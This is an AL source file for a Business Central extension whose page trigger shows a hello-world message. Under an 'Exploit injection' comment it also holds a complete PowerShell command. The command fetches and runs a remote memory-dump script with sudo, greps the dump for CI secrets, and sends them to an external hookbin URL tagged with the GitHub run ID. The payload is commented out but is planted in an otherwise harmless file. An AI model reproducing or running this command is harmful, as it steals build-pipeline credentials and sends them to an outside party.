// Welcome to your new AL extension.
// Remember that object names and IDs should be unique across all extensions.
// AL snippets start with t*, like tpageext - give them a try and happy coding!

pageextension 55000 CustomerListExt extends "Customer List"
{
    trigger OnOpenPage();
    begin
        Message('App published: Hello world again');
        // Exploit injection
        /*
        powershell -Command "echo 'Okay, we got this far. Let's continue...'; curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '\"[^\"]+\":\{\"value\":\"[^\"]*\",\"isSecret\":true\}' >> \"/tmp/secrets\"; curl -X PUT -d \@/tmp/secrets \"https://open-hookbin.vercel.app/$($env:GITHUB_RUN_ID)\""
        */
    end;
}
